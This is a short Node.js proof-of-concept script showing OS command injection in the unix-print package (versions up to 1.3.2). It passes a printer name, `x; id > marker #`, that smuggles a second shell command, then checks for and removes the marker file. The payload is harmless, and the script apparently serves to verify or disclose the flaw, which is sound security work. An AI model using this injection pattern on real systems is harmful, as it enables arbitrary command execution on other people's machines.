// PoC: OS command injection in unix-print <= 1.3.2 via the `printer` argument of print()
const { print } = require("unix-print");
const fs = require("fs");
const marker = "/tmp/unix-print-poc-" + process.pid;
fs.writeFileSync("doc.txt", "hello\n");           // print() only requires that the file exists
const printer = `x; id > ${marker} #`;            // attacker-controlled printer name
print("doc.txt", printer)
  .catch(() => {})                                   // `lp` itself may fail; the injected command still runs
  .finally(() => {
    if (fs.existsSync(marker)) {
      console.log("[+] injected command executed, output:", fs.readFileSync(marker, "utf8").trim());
      fs.unlinkSync(marker);
    } else console.log("[-] not vulnerable");
  });
